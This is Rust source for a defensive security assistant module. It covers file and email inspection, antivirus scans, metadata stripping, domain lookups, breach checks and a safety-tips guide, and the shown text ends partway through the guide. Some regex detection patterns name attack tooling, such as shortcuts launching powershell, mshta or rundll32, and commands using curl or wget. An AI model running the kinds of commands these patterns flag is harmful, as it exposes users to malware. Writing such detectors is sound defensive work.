// The Security and privacy Hand (Bob's hands-security.js and security-guide.js): the assistant as a security
// sidekick. Defence only.
//   security_check   read-only health checks (antivirus, firewall, updates, startup items, open ports). No card.
//   defender_scan    a Defender quick, full or one-file scan, or new definitions (ClamAV on Linux). Card first.
//   inspect_file     look at a download, script, email or document without opening or running it. No card.
//   strip_metadata   clean copies of photos and Office files without their hidden details. Card first, with rows.
//   osint_lookup     public records about a website, link, email sender or internet address (Web search on).
//   check_exposure   the user's own exposure: breaches of a site, how to check an email, the password box.
//   security_tips    notes on staying safe, op-sec habits and careful research (on the computer, no internet).
// The Hand never switches protection off, adds exclusions, allows or restores threats, disables startup items, or
// researches private people (where they live, who is behind a username, their phone number): PEOPLE gets a plain no.
//
// Deliberate wording differences from Bob, recorded in house.rs TOOLS where a recording shows them: plain words
// ("Danger:", "Warning:", "Note:", "OK:") for his status marks, "computer" for "replicant matrix", and the app or the
// Hand where his words named Bob.

use super::office_hand::{can_read, can_write, free_name, kb, office_dir, Ox};
use super::security_files as sf;
use super::security_system::{self as sys, Here, Sys};
use super::security_web::{self as web, Net};
use super::{Env, Os};
use crate::{hands, js};
use serde_json::{json, Value};
use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::Duration;

pub const TOOLS: &[&str] = &["security_check", "defender_scan", "inspect_file", "strip_metadata", "osint_lookup", "check_exposure", "security_tips"];

const MAX_TEXT: usize = 1_000_000;
const MEDIA: &[&str] = &["mp3", "m4a", "flac", "ogg", "wav", "mp4", "mov", "mkv", "webm", "m4v"];

/// Never people-finding: these words in a look-up get a plain no.
pub const PEOPLE: &str = r"\b(where (does|do|did) (he|she|they|this person|my ex)|home address|find (his|her|their|this person'?s?) (address|number|phone|real name|location|identity)|who is behind (this|the|that) (account|username|profile|handle)|dox+|track (him|her|them|someone|a person|my (ex|wife|husband|girlfriend|boyfriend|partner))|phone number lookup|reverse phone)\b";
pub const NOT_PEOPLE: &str = "That would be researching a private person, which I don't do: finding where someone lives, who is behind an account, or their phone number is the kind of digging that hurts people, even when it starts as curiosity. I can check a website, a link, an email sender or a company, and I can help you check your own footprint. If someone is threatening or harassing you, keep the evidence and report it to the platform and the police.";

/// web.js WEB_OFF, with the switch where Lightsmith keeps it.
const WEB_OFF: &str = "Web search is off, so I can't look things up online. To let me, turn on Web search in Settings, Tools, then ask again.";

fn os_key(os: Os) -> &'static str {
    match os {
        Os::Win => "win",
        Os::Mac => "mac",
        Os::Linux => "linux",
    }
}

fn off(env: &Env) -> Result<(), String> {
    if hands::hand_on(&env.cfg, "security", os_key(env.os)) {
        Ok(())
    } else {
        Err(hands::hand_off_why(&env.cfg, "security", os_key(env.os)))
    }
}

fn base(p: &str) -> String {
    Path::new(p).file_name().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default()
}

/// A sign's or detail's level in words (Bob's marks: nothing, info, warning, stop; "-" for none).
pub fn mark(level: u8) -> &'static str {
    match level {
        1 => "Note:",
        2 => "Warning:",
        3 => "Danger:",
        _ => "-",
    }
}

/// verdict: the worst sign, in words.
pub fn verdict(signs: &[sf::Sign]) -> &'static str {
    match signs.iter().map(|s| s.level).max().unwrap_or(0) {
        3.. => "Looks dangerous.",
        2 => "Be careful: some warning signs.",
        1 => "A few things worth knowing, nothing alarming.",
        _ => "Nothing alarming found.",
    }
}

fn list_signs(signs: &[sf::Sign]) -> String {
    signs.iter().map(|s| format!("{} {}", mark(s.level), s.says)).collect::<Vec<_>>().join("\n")
}

fn sorted(mut signs: Vec<sf::Sign>) -> Vec<sf::Sign> {
    signs.sort_by(|a, b| b.level.cmp(&a.level));
    signs
}

/// The computer as the Hand reaches it: its programs and files, the web and DNS, and the stop button.
pub struct Ways<'a> {
    pub sys: &'a dyn Sys,
    pub net: &'a dyn Net,
    pub stop: &'a AtomicBool,
    pub now: i64,
    /// A line for the chat while something runs (a scan).
    pub status: &'a dyn Fn(&str),
}

fn here<'a>(env: &Env, w: &'a Ways<'a>, keys: &'a std::collections::BTreeMap<String, String>) -> Here<'a> {
    Here { sys: w.sys, env: keys, home: PathBuf::from(&env.home_dir), now: w.now as f64, stop: w.stop }
}

fn keys(env: &Env) -> std::collections::BTreeMap<String, String> {
    env.machine.as_ref().map(|m| m.env.clone()).unwrap_or_default()
}

// ---------------------------------------------------------------- inspect_file

fn say_email(e: &sf::Email) -> String {
    let auth: Vec<String> = [("SPF", &e.spf), ("DKIM", &e.dkim), ("DMARC", &e.dmarc)].iter().filter(|(_, v)| !v.is_empty()).map(|(k, v)| format!("{k} {v}")).collect();
    let links = if e.links.is_empty() {
        String::new()
    } else {
        let each: Vec<String> = e.links.iter().take(8).map(|l| {
            let site = sf::link_signs(&l.href).site;
            let shown = if !l.shows.is_empty() && l.shows != l.href { format!("\"{}\" \u{2192} ", js::slice(&l.shows, 40)) } else { String::new() };
            format!("{shown}{}", if site.is_empty() { l.href.clone() } else { site })
        }).collect();
        format!("\nLinks: {}", each.join("; "))
    };
    format!(
        "Email from {}{}{}. {} {}{links}{}",
        if e.from.is_empty() { "(no sender)" } else { &e.from },
        if e.subject.is_empty() { String::new() } else { format!(", \"{}\"", e.subject) },
        if e.date.is_empty() { String::new() } else { format!(", {}", e.date) },
        if auth.is_empty() { "No sender checks recorded (paste the full headers to see them).".to_string() } else { format!("Checks by the receiving server: {}.", auth.join(", ")) },
        if e.hops > 0 { format!("Passed through {} mail servers.", e.hops) } else { String::new() },
        if e.attachments.is_empty() { String::new() } else { format!("\nAttachments: {}", e.attachments.join(", ")) }
    )
}

/// inspectText: pasted text (an email with its headers, a command, a script, a link).
pub fn inspect_text(t: &str) -> String {
    let head: String = t.chars().take(4000).collect();
    if super::jsre::test(r"^(received|from|return-path|delivered-to|message-id|subject|to|date|dkim-signature|authentication-results):", "im", &head) && super::jsre::test("^from:", "im", t) {
        let e = sf::read_email(t);
        let s = format!("{}\n{}\n{}\nI only read the text; no links were opened.", verdict(&e.signs), list_signs(&e.signs), say_email(&e));
        return super::jsre::replace(r"\n\n+", "g", &s, "\n");
    }
    let s = sf::scan_script(t);
    let urls: Vec<(String, sf::Link)> = s.urls.iter().map(|u| (u.clone(), sf::link_signs(u))).collect();
    let mut signs = s.found.clone();
    for (u, l) in &urls {
        for x in l.signs.iter().filter(|x| x.level >= 2) {
            signs.push(sf::Sign { level: x.level, says: format!("{}: it {}", if l.site.is_empty() { u.clone() } else { l.site.clone() }, x.says) });
        }
    }
    let code = super::jsre::test(r"[;{}$|]|\b(powershell|cmd|function|var|const|Set-|Get-|Invoke-|echo|curl|wget)\b", "i", t);
    if !code && urls.is_empty() {
        return "That reads like ordinary text, with no commands or links in it. If it's an email, paste it with its headers (\"Show original\" or \"View source\") and I can check where it really came from.".into();
    }
    let signs = sorted(signs);
    [
        verdict(&signs).to_string(),
        list_signs(&signs),
        if s.decoded.is_empty() { String::new() } else { format!("The scrambled part says (decoded for reading only, not run):\n{}", s.decoded) },
        if urls.is_empty() { String::new() } else { format!("Links: {}", urls.iter().map(|(u, l)| if l.site.is_empty() { u.clone() } else { l.site.clone() }).collect::<Vec<_>>().join(", ")) },
        if code && signs.iter().any(|x| x.level >= 2) { "Don't paste this into PowerShell, Run (Windows+R) or a terminal.".to_string() } else { String::new() },
        "I only read it; nothing was run or opened.".to_string(),
    ]
    .into_iter()
    .filter(|x| !x.is_empty())
    .collect::<Vec<_>>()
    .join("\n")
}

/// inspectFile for a file already allowed (canRead). `signature`: Windows' word on who signed a program, when asked.
pub fn inspect_path(f: &Path, win: bool, signature: &dyn Fn(&Path) -> Option<(String, String)>) -> Result<String, String> {
    let fs_ = js::ps(f);
    let size = std::fs::metadata(f).map_err(|e| e.to_string())?.len();
    let mut head = vec![0u8; size.min(0x8010) as usize];
    {
        use std::io::Read;
        let mut file = std::fs::File::open(f).map_err(|e| e.to_string())?;
        let mut got = 0;
        while got < head.len() {
            match file.read(&mut head[got..]) {
                Ok(0) | Err(_) => break,
                Ok(n) => got += n,
            }
        }
        head.truncate(got);
    }
    let ext = sf::ext_of(&fs_);
    let (kind, says) = sf::real_kind(&head);
    let mut signs: Vec<sf::Sign> = sf::name_tricks(&fs_).into_iter().map(|t| sf::Sign { level: 3, says: t }).collect();
    let mut lines: Vec<String> = Vec::new();
    let fits = ext.is_empty() || kind == ext || sf::same(kind).contains(&ext.as_str()) || (kind == "text" && !super::jsre::test(r"^(exe|dll|pdf|png|jpe?g|gif|webp|zip|docx|xlsx|pptx|mp[34])$", "", &ext));
    if !fits {
        signs.push(sf::Sign { level: if ["exe", "lnk", "ole", "iso", "zip"].contains(&kind) { 3 } else { 2 }, says: format!("its name says .{ext} but inside it is {says}") });
    }
    if ["exe", "scr", "com", "pif", "cpl", "msi"].contains(&ext.as_str()) || kind == "exe" {
        signs.push(sf::Sign { level: 1, says: "it is a program: it can do anything you can do once it runs".into() });
    }
    if ["iso", "img", "vhd", "vhdx"].contains(&ext.as_str()) {
        signs.push(sf::Sign { level: 2, says: "disc images are used to slip programs past Windows' \"downloaded from the internet\" warning".into() });
    }
    if ext == "lnk" || kind == "lnk" {
        let s = format!("{}{}", String::from_utf16_lossy(&head.chunks_exact(2).map(|p| u16::from_le_bytes([p[0], p[1]])).collect::<Vec<_>>()), sf::latin1(&head));
        let runs = super::jsre::test(r"powershell|cmd\.exe|mshta|wscript|rundll32|http", "i", &s);
        signs.push(sf::Sign { level: if runs { 3 } else { 2 }, says: if runs { "a shortcut that runs a command (a common email-attachment trick)".into() } else { "a shortcut: it can point at anything".into() } });
    }
    if let Some(m) = sf::mark_of_the_web(f, win) {
        lines.push(format!("Came from: {}{}{}.", m.says, if m.from.is_empty() { String::new() } else { format!(" ({})", m.from) }, if m.page.is_empty() { String::new() } else { format!(", linked from {}", m.page) }));
    }
    if win && (kind == "exe" || ["msi", "ps1", "psm1", "vbs", "js", "cab", "appx", "msix", "sys", "dll"].contains(&ext.as_str())) {
        if let Some((sig, signer)) = signature(f) {
            if sig == "Valid" {
                lines.push(format!("Signed by: {signer} (signature checks out). That tells you who made it, not that it's safe."));
            } else {
                signs.push(sf::Sign {
                    level: if kind == "exe" { 2 } else { 1 },
                    says: if sig == "NotSigned" { "not signed by its maker, so there's no way to tell who made it".into() } else { format!("its signature is {sig}{}", if signer.is_empty() { String::new() } else { format!(" (claims {signer})") }) },
                });
            }
        }
    }
    if kind == "text" && (sf::SCRIPT_EXT.contains(&ext.as_str()) || ext.is_empty()) && size <= MAX_TEXT as u64 {
        let t = String::from_utf8_lossy(&std::fs::read(f).unwrap_or_default()).into_owned();
        let s = sf::scan_script(&t);
        signs.extend(s.found);
        if !s.decoded.is_empty() {
            lines.push(format!("The scrambled part says (decoded for reading only, not run):\n{}", s.decoded));
        }
        if !s.urls.is_empty() {
            lines.push(format!("Addresses inside: {}", s.urls.join(", ")));
        }
    }
    if ext == "eml" && size <= 20_000_000 {
        let e = sf::read_email(&sf::latin1(&std::fs::read(f).unwrap_or_default()));
        lines.push(say_email(&e));
        signs.extend(e.signs);
    }
    let details = (["zip", "pdf", "jpg", "png", "webp"].contains(&kind) && size <= 200_000_000).then(|| sf::hidden_details(f));
    if let Some(d) = &details {
        signs.extend(d.risks.clone());
    }
    let hash = if size <= 2 * 1024 * 1024 * 1024 { crate::hash::sha256_file(f).unwrap_or_default() } else { String::new() };
    let signs = sorted(signs);
    let mut out = vec![format!("{}: {}, really {says}. {}", base(&fs_), kb(size), verdict(&signs))];
    if !signs.is_empty() {
        out.push(list_signs(&signs));
    }
    out.extend(lines);
    match &details {
        Some(d) if !d.found.is_empty() => out.push(format!(
            "Hidden details someone could read if you share it:\n{}\n(strip_metadata makes a clean copy{}.)",
            d.found.iter().map(|x| format!("{} {}: {}", mark(x.level), x.what, x.value)).collect::<Vec<_>>().join("\n"),
            if sf::CLEANABLE.contains(&ext.as_str()) { "" } else { ", for pictures and Word/Excel/PowerPoint files" }
        )),
        Some(_) => out.push("No hidden personal details found inside.".into()),
        None => {}
    }
    if !hash.is_empty() {
        out.push(format!("SHA-256: {hash} (paste it into virustotal.com to see what dozens of antiviruses think, without uploading the file)."));
    }
    out.push("I only read the file; nothing was opened or run. A clean result isn't a guarantee.".into());
    Ok(out.join("\n"))
}

// ---------------------------------------------------------------- strip_metadata

/// One row of a cleaning plan.
#[derive(Debug, Clone, Default)]
pub struct Row {
    pub id: String,
    pub from: String,
    pub to: String,
    pub note: String,
    pub blocked: String,
}

/// planStrip: one row per file, blocked rows saying why.
#[derive(Debug, Clone, Default)]
pub struct Plan {
    pub rows: Vec<Row>,
    pub label: String,
}

fn ffmpeg(env: &Env) -> Option<String> {
    crate::setup::find_ffmpeg(&env.cfg, env.machine.as_ref()?).map(|f| f.exe)
}

pub fn plan_strip(ox: &Ox, args: &Value) -> Result<Plan, String> {
    let env = ox.env;
    let list: Vec<String> = js::concat_list(args.get("paths").filter(|v| js::truthy(Some(v))).or_else(|| args.get("path"))).iter().filter(|v| js::truthy(Some(v))).map(|v| js::string(Some(v))).take(51).collect();
    if list.is_empty() {
        return Err("Which files? Give their full paths.".into());
    }
    if list.len() > 50 {
        return Err("I clean up to 50 files at a time.".into());
    }
    let ff = ffmpeg(env);
    let mut taken: HashSet<String> = HashSet::new();
    let mut rows = Vec::new();
    for (i, p) in list.iter().enumerate() {
        let mut row = Row { id: (i + 1).to_string(), from: p.clone(), ..Default::default() };
        let r = (|| -> Result<(), String> {
            let from = can_read(ox, Some(&json!(p)))?;
            row.from = js::ps(&from);
            let ext = sf::ext_of(&row.from);
            let media = MEDIA.contains(&ext.as_str());
            if !sf::CLEANABLE.contains(&ext.as_str()) && !(media && ff.is_some()) {
                return Err(if media {
                    "sound and video need FFmpeg (Settings, Engines)".into()
                } else if ext == "pdf" {
                    "I can't clean PDFs yet; re-save it from the app that made it with its \"remove personal information\" option".into()
                } else {
                    format!("I can clean pictures (jpg, png, webp), Word, Excel and PowerPoint files{}, not .{ext}", if ff.is_some() { ", and sound and video" } else { "" })
                });
            }
            let name = crate::recycle::parse_name(&from).0;
            let folder = args.get("folder").filter(|v| js::truthy(Some(v)));
            let dir = match folder {
                Some(f) => js::resolve(Path::new(&js::string(Some(f)))),
                None => from.parent().map(Path::to_path_buf).unwrap_or_default(),
            };
            let want = dir.join(format!("{name}-clean.{ext}"));
            let to = match can_write(ox, &free_name(&want, &taken)) {
                Ok(t) => t,
                Err(e) if folder.is_some() => return Err(e),
                Err(_) => can_write(ox, &free_name(&office_dir(&env.cfg).join(want.file_name().unwrap_or_default()), &taken))?,
            };
            row.to = js::ps(&to);
            taken.insert(row.to.to_lowercase());
            let d = if sf::CLEANABLE.contains(&ext.as_str()) { sf::hidden_details(&from) } else { sf::Details::default() };
            let mut whats: Vec<String> = Vec::new();
            for x in &d.found {
                if !whats.contains(&x.what) {
                    whats.push(x.what.clone());
                }
            }
            whats.truncate(6);
            let first = if !whats.is_empty() {
                format!("{} removed{}", whats.join(", "), if super::jsre::test(r"^(docx|xlsx|pptx|docm|xlsm|pptm)$", "", &ext) { " (comments and tracked changes stay: remove those in Office)" } else { "" })
            } else if media {
                "Tags like title, artist, location and recording device removed (with FFmpeg)".into()
            } else {
                "Nothing personal found, but a clean copy is made anyway".into()
            };
            row.note = format!("{first}; the original isn't touched");
            Ok(())
        })();
        if let Err(e) = r {
            row.blocked = e;
        }
        rows.push(row);
    }
    let ok = rows.iter().filter(|r| r.blocked.is_empty()).count();
    if ok == 0 {
        return Err(if rows.len() == 1 { rows[0].blocked.clone() } else { format!("None of those can be cleaned: {}", rows.iter().map(|r| format!("{} ({})", base(&r.from), r.blocked)).collect::<Vec<_>>().join("; ")) });
    }
    let label = format!("Make {} without hidden details", if ok == 1 { "a clean copy".to_string() } else { format!("{ok} clean copies") });
    Ok(Plan { rows, label })
}

/// The card for a plan: its text and the rows (brain-tool-runs.js: a check with plan rows is a Hand's card).
pub fn strip_card(p: &Plan) -> (String, Value) {
    let rows: Vec<Value> = p.rows.iter().map(|r| {
        let mut v = json!({ "id": r.id, "op": "clean", "from": r.from, "to": r.to, "note": r.note });
        if !r.blocked.is_empty() {
            v["blocked"] = json!(r.blocked);
        }
        v
    }).collect();
    (format!("{}. The originals stay as they are, and nothing is overwritten.", p.label), json!({ "plan": rows, "hand": true }))
}

/// cleanOne: one clean copy, never over a file that is there.
fn clean_one(env: &Env, w: &Ways, src: &Path, out: &Path) -> Result<(), String> {
    let ext = sf::ext_of(&js::ps(src));
    let write_new = |bytes: Vec<u8>| -> Result<(), String> {
        use std::io::Write;
        let mut f = std::fs::OpenOptions::new().write(true).create_new(true).open(out).map_err(|e| e.to_string())?;
        f.write_all(&bytes).map_err(|e| e.to_string())
    };
    let read = || std::fs::read(src).map_err(|e| e.to_string());
    match ext.as_str() {
        "jpg" | "jpeg" => write_new(sf::clean_jpeg(&read()?)?),
        "png" => write_new(sf::clean_png(&read()?)),
        "webp" => write_new(sf::clean_webp(&read()?)),
        "docx" | "xlsx" | "pptx" | "docm" | "xlsm" | "pptm" => sf::clean_office(src, out),
        e if MEDIA.contains(&e) => {
            let Some(exe) = ffmpeg(env) else { return Err(format!("can't clean .{ext}")) };
            let args: Vec<String> = ["-nostdin", "-n", "-hide_banner", "-loglevel", "error", "-i", &js::ps(src), "-map", "0", "-map_metadata", "-1", "-map_chapters", "-1", "-c", "copy", "-fflags", "+bitexact", &js::ps(out)].iter().map(|s| s.to_string()).collect();
            let r = w.sys.run(&exe, &args, &[], w.stop, Duration::from_secs(6 * 3600))?;
            if r.code == Some(0) {
                Ok(())
            } else {
                let _ = std::fs::remove_file(out);
                let last = js::trim(&r.err).split('\n').next_back().unwrap_or("").to_string();
                Err(if last.is_empty() { format!("FFmpeg stopped ({})", r.code.map_or("null".into(), |c| c.to_string())) } else { last })
            }
        }
        _ => Err(format!("can't clean .{ext}")),
    }
}

pub fn run_strip(ox: &Ox, w: &Ways, plan: &Plan, picked: Option<&[String]>, made: &mut Vec<String>) -> Result<String, String> {
    let env = ox.env;
    let (mut saved, mut failed): (Vec<String>, Vec<String>) = (Vec::new(), Vec::new());
    for row in &plan.rows {
        if !row.blocked.is_empty() || picked.is_some_and(|p| !p.contains(&row.id)) {
            continue;
        }
        if w.stop.load(Ordering::SeqCst) {
            break;
        }
        let r = (|| -> Result<String, String> {
            can_read(ox, Some(&json!(row.from)))?;
            let out = can_write(ox, &free_name(Path::new(&row.to), &HashSet::new()))?;
            if let Some(d) = out.parent() {
                std::fs::create_dir_all(d).map_err(|e| e.to_string())?;
            }
            clean_one(env, w, Path::new(&row.from), &out)?;
            let outs = js::ps(&out);
            let left: Vec<String> = if sf::CLEANABLE.contains(&sf::ext_of(&outs).as_str()) { sf::hidden_details(&out).found.into_iter().filter(|x| !super::jsre::test("Comments|Tracked|Speaker|Title|Template", "", &x.what)).map(|x| x.what).collect() } else { Vec::new() };
            let size = std::fs::metadata(&out).map(|m| m.len()).unwrap_or(0);
            made.push(outs.clone());
            Ok(format!("Saved {outs} ({}).{}", kb(size), if left.is_empty() { String::new() } else { format!(" Still inside: {}.", left.join(", ")) }))
        })();
        match r {
            Ok(s) => saved.push(s),
            Err(e) => failed.push(format!("{} ({e})", base(&row.from))),
        }
    }
    if saved.is_empty() {
        return Ok(format!("Error: nothing was cleaned. {}", if failed.is_empty() { "Nothing was ticked.".to_string() } else { failed.join("; ") }));
    }
    let mut lines = saved;
    if !failed.is_empty() {
        lines.push(format!("Not done: {}", failed.join("; ")));
    }
    lines.push("Check the picture itself too: house numbers, street signs, screens and mail in the background.".into());
    Ok(lines.join("\n"))
}

// ---------------------------------------------------------------- defender_scan

/// What a scan will do.
pub struct Scan {
    pub kind: String,
    pub target: String,
    pub exe: String,
    pub args: Vec<String>,
}

fn has_drive(s: &str) -> bool {
    let b = s.as_bytes();
    b.len() >= 3 && b[0].is_ascii_alphabetic() && b[1] == b':' && (b[2] == b'/' || b[2] == b'\\')
}

/// scanPlan.
pub fn scan_plan(env: &Env, h: &Here, args: &Value) -> Result<Scan, String> {
    let kind = js::str_in(args.get("kind"), &["quick", "full", "file", "update"]).unwrap_or("quick").to_string();
    let mut target = String::new();
    if kind == "file" {
        let p = js::string_or_empty(args.get("path"));
        target = js::ps(&js::resolve(Path::new(&p)));
        if p.is_empty() || !(js::is_abs(&p) || has_drive(&p)) {
            return Err("A one-file scan needs the full path of a file or folder.".into());
        }
        if !h.sys.exists(Path::new(&target)) {
            return Err(format!("There's nothing at {target}."));
        }
    }
    if env.os == Os::Linux {
        let a = sys::clam_plan(h, &kind, &target)?;
        let Some(exe) = sys::clamscan(h) else { return Err("ClamAV isn't installed, so I can't scan. Install \"ClamAV\" from your software centre and ask again.".into()) };
        return Ok(Scan { kind, target, exe, args: a });
    }
    let Some(exe) = sys::mp_cmd_run(h) else { return Err("Microsoft Defender's scanner isn't on this computer (another antivirus may be in charge), so I can't start a scan. Use that antivirus's own window.".into()) };
    let a = sys::scan_args(&kind, &target);
    Ok(Scan { kind, target, exe, args: a })
}

fn scan_check(env: &Env, h: &Here, args: &Value) -> Result<(String, Value), String> {
    let p = scan_plan(env, h, args)?;
    if env.os == Os::Linux {
        let text = format!("{}. It only reports what it finds; nothing is moved or deleted.", if p.kind == "file" { format!("Scan with ClamAV (just this): {}", p.target) } else { "Scan Downloads and Desktop with ClamAV".into() });
        return Ok((text, json!({ "command": format!("clamscan {}", p.args.join(" ")), "cwd": "", "hand": true })));
    }
    let what = match p.kind.as_str() {
        "quick" => "Scan with Defender (quick, a few minutes)".to_string(),
        "full" => "Scan with Defender (full: the whole computer, an hour or more, in the background)".into(),
        "file" => format!("Scan with Defender (just this): {}", p.target),
        _ => "Update Defender's virus definitions".into(),
    };
    Ok((format!("{what}. Defender handles anything it finds the way it is set to (usually quarantine)."), json!({ "command": format!("MpCmdRun.exe {}", p.args.join(" ")), "cwd": "", "hand": true })))
}

fn scan_run(env: &Env, w: &Ways, h: &Here, args: &Value) -> Result<String, String> {
    let p = scan_plan(env, h, args)?;
    let hour = Duration::from_secs(3600);
    if env.os == Os::Linux {
        (w.status)("ClamAV is scanning\u{2026}");
        let r = w.sys.run(&p.exe, &p.args, &[], w.stop, hour)?;
        return Ok(sys::say_clam(&p.kind, &r));
    }
    (w.status)(if p.kind == "update" { "Updating Defender\u{2026}" } else { "Defender is scanning\u{2026}" });
    if p.kind == "full" {
        w.sys.start(&p.exe, &p.args)?;
        return Ok(sys::say_scan("full", true, &sys::Ran::default()));
    }
    let r = w.sys.run(&p.exe, &p.args, &[], w.stop, hour)?;
    Ok(sys::say_scan(&p.kind, false, &r))
}

// ---------------------------------------------------------------- osint_lookup and check_exposure

fn web_on(env: &Env) -> Result<(), String> {
    if super::run_tools::web_on(&env.cfg) {
        Ok(())
    } else {
        Err(WEB_OFF.into())
    }
}

fn is_ip(s: &str) -> bool {
    s.parse::<std::net::IpAddr>().is_ok()
}

pub fn osint(env: &Env, net: &dyn Net, args: &Value, now: f64) -> Result<String, String> {
    let v = js::trim(&js::string_or_empty(args.get("value"))).to_string();
    if v.is_empty() {
        return Err("What should I look up?".into());
    }
    if super::jsre::test(PEOPLE, "i", &v) {
        return Ok(NOT_PEOPLE.into());
    }
    let kind = js::string_or_empty(args.get("kind"));
    let on = super::run_tools::web_on(&env.cfg);
    if kind == "link" {
        let url = if super::jsre::test(r"^[a-z]+:\/\/", "i", &v) { v.clone() } else { format!("https://{v}") };
        let mut hops: Option<Vec<web::Hop>> = None;
        if js::truthy(args.get("follow")) {
            web_on(env)?;
            hops = Some(web::follow_link(net, &url).unwrap_or_else(|e| vec![web::Hop { url: url.clone(), status: None, note: e }]));
        }
        let last = hops.as_ref().and_then(|h| h.last()).map(|h| h.url.clone()).unwrap_or_else(|| url.clone());
        let site = super::web::Url::parse(&last).and_then(|u| web::clean_domain(u.hostname()).ok()).unwrap_or_default();
        let facts = if !site.is_empty() && on {
            let rdap = web::rdap_domain(net, &site).ok().flatten();
            let d = web::dns_facts(net, &site);
            web::say_domain(&site, rdap.as_ref(), Some(&d), None, None, now)
        } else {
            String::new()
        };
        return Ok(format!("{}{}", web::say_link(&url, hops.as_deref(), &facts), if on { "" } else { "\n(Web search is off, so I only read the address itself. Switch it on and I can check the site's age and records too.)" }));
    }
    web_on(env)?;
    if kind == "ip" {
        let ip = v.trim_start_matches('[').trim_end_matches(']').to_string();
        if !is_ip(&ip) {
            return Err(format!("\"{v}\" isn't an IP address."));
        }
        if super::web::is_private_host(&ip) {
            return Ok(format!("{ip} is a private address: it's a device on a home or work network (yours or someone's), not something on the internet, so there's no public record to look up."));
        }
        return Ok(web::say_ip(&ip, web::rdap_ip(net, &ip)?.as_ref()));
    }
    let domain = web::clean_domain(&v)?;
    let rdap = web::rdap_domain(net, &domain).ok().flatten();
    let d = web::dns_facts(net, &domain);
    if kind == "sender" {
        let who = if v.contains('@') { v.clone() } else { format!("someone@{domain}") };
        return Ok(web::say_sender(&who, Some(&d), rdap.as_ref(), now));
    }
    let certs = web::cert_history(net, &domain);
    let breaches = web::breaches_for_site(net, &domain).ok();
    Ok(web::say_domain(&domain, rdap.as_ref(), Some(&d), certs.as_ref(), breaches.as_deref(), now))
}

pub fn exposure(env: &Env, net: &dyn Net, args: &Value) -> Result<String, String> {
    match js::string_or_empty(args.get("kind")).as_str() {
        "password" => Ok("Never type a password into the chat (it would be saved in the chat history). Use the \"Check a password safely\" box under the Security and privacy Hand in Settings, Hands: it scrambles the password on this computer and only sends the first 5 characters of the scramble to Have I Been Pwned, so the password itself never leaves.".into()),
        "email" => Ok("Your email: go to haveibeenpwned.com and type it in (free on their site), and switch on their \"Notify me\" alerts. Mozilla Monitor does the same with removal help. I don't send your email address anywhere myself. For every breach it lists, change that site's password and any place you reused it, and turn on two-step sign-in. Want me to check a particular site's breaches? Give me its name.".into()),
        "footprint" => Ok(tips_for("footprint")),
        _ => {
            web_on(env)?;
            let domain = web::clean_domain(&js::string_or_empty(args.get("value")))?;
            Ok(web::say_breaches_for_site(&domain, &web::breaches_for_site(net, &domain)?))
        }
    }
}

// ---------------------------------------------------------------- security_tips

/// One topic of the notes.
pub struct Topic {
    pub id: &'static str,
    pub title: &'static str,
    pub words: &'static str,
    pub text: &'static str,
}

/// security-guide.js GUIDE: the notes, kept on the computer so they cost nothing until asked for. Bob's text, with
/// "computer" for his "replicant matrix" and the app in place of Bob by name.
pub const GUIDE: &[Topic] = &[
    Topic { id: "phishing", title: "Spotting phishing (fake emails, texts and pages)", words: "phishing scam email text sms fake login link smishing", text: r##"Signs: pressure ("within 24 hours", "account suspended"), a request to sign in, pay or "verify", a sender name that doesn't match the address, links whose real address isn't the company's own site, attachments you didn't expect (especially .zip, .html, .iso, Office files asking to "Enable content"), and payment by gift card, crypto or e-transfer.
What to do: don't click. Go to the company yourself (type the address or use their app) and check there. Phone them on a number from their real site or your card, never the one in the message. In email, "Show original" (Gmail) or "View source" (Outlook) shows the headers; paste them into the chat to check SPF/DKIM/DMARC and where it really came from.
Already clicked or typed a password? Change that password now (and anywhere you reused it), turn on two-step sign-in, sign out other sessions, and watch the account. Typed card details? Call the bank. In Canada, report scams to the Canadian Anti-Fraud Centre (antifraudcentre-centreantifraude.ca, 1-888-495-8501)."## },
    Topic { id: "passwords", title: "Passwords that hold up", words: "password passphrase manager reuse strong", text: r##"One different password for every account; reuse is how one breach becomes ten. A password manager makes that painless (Bitwarden is free and open source; KeePassXC keeps everything offline; browser managers beat reusing). For things you must remember (the manager itself, your computer), use a passphrase of 4-6 random words. Length beats symbols.
Never give a password to anyone who contacts you, this app included: it never needs one. Check whether a password has leaked with the "Check a password safely" box under the Security Hand in Settings: only 5 characters of a scrambled fingerprint leave this computer."## },
    Topic { id: "2fa", title: "Two-step sign-in (2FA)", words: "2fa mfa two factor two-step authenticator passkey sms code", text: r##"Turn it on first for: email (it resets everything else), your password manager, bank, Microsoft/Google/Apple account, and gaming/social accounts worth stealing. Best to worst: passkeys or a security key, an authenticator app (Aegis, 2FAS, Microsoft or Google Authenticator), then text messages (still far better than nothing).
Save the recovery codes somewhere safe and offline. No real company asks you to read a code back to them; anyone who does is taking over your account. Ask your phone carrier for a port-out PIN or account PIN, which stops SIM-swap attacks."## },
    Topic { id: "updates", title: "Updates", words: "update patch windows update driver browser outdated", text: r##"Most break-ins use holes that already have a fix. Keep Windows Update on, restart when it asks, and keep browsers, Discord, Steam, graphics drivers, and anything that opens files (PDF readers, 7-Zip, Office) up to date. Uninstall what you don't use; less software means fewer holes. Phones: install updates and keep apps from the official store."## },
    Topic { id: "backups", title: "Backups (your undo button for ransomware and dead drives)", words: "backup restore ransomware 3-2-1 copy drive cloud", text: r##"The 3-2-1 habit: 3 copies of what matters, on 2 different kinds of storage, 1 kept away from this computer (cloud, or a drive at a friend's or unplugged in a drawer). An always-plugged-in drive can be encrypted along with this computer, so unplug it after a backup. Windows: File History or Windows Backup; for projects, a git remote counts as one copy. Test a restore now and then: a backup you've never restored is a hope, not a backup."## },
    Topic { id: "wifi", title: "Wi-Fi and public networks", words: "wifi wi-fi public hotspot vpn cafe airport hotel", text: r##"On public Wi-Fi, sites with https are still encrypted, so the big risks are fake hotspots with a familiar name and sign-in pages asking for too much. Mark public networks as Public in Windows (that turns off file sharing and discovery). Turn off auto-join for open networks. A VPN hides your traffic from the hotspot but not from the VPN company; it doesn't make you anonymous and doesn't stop phishing. Your phone's hotspot is often safer than café Wi-Fi."## },
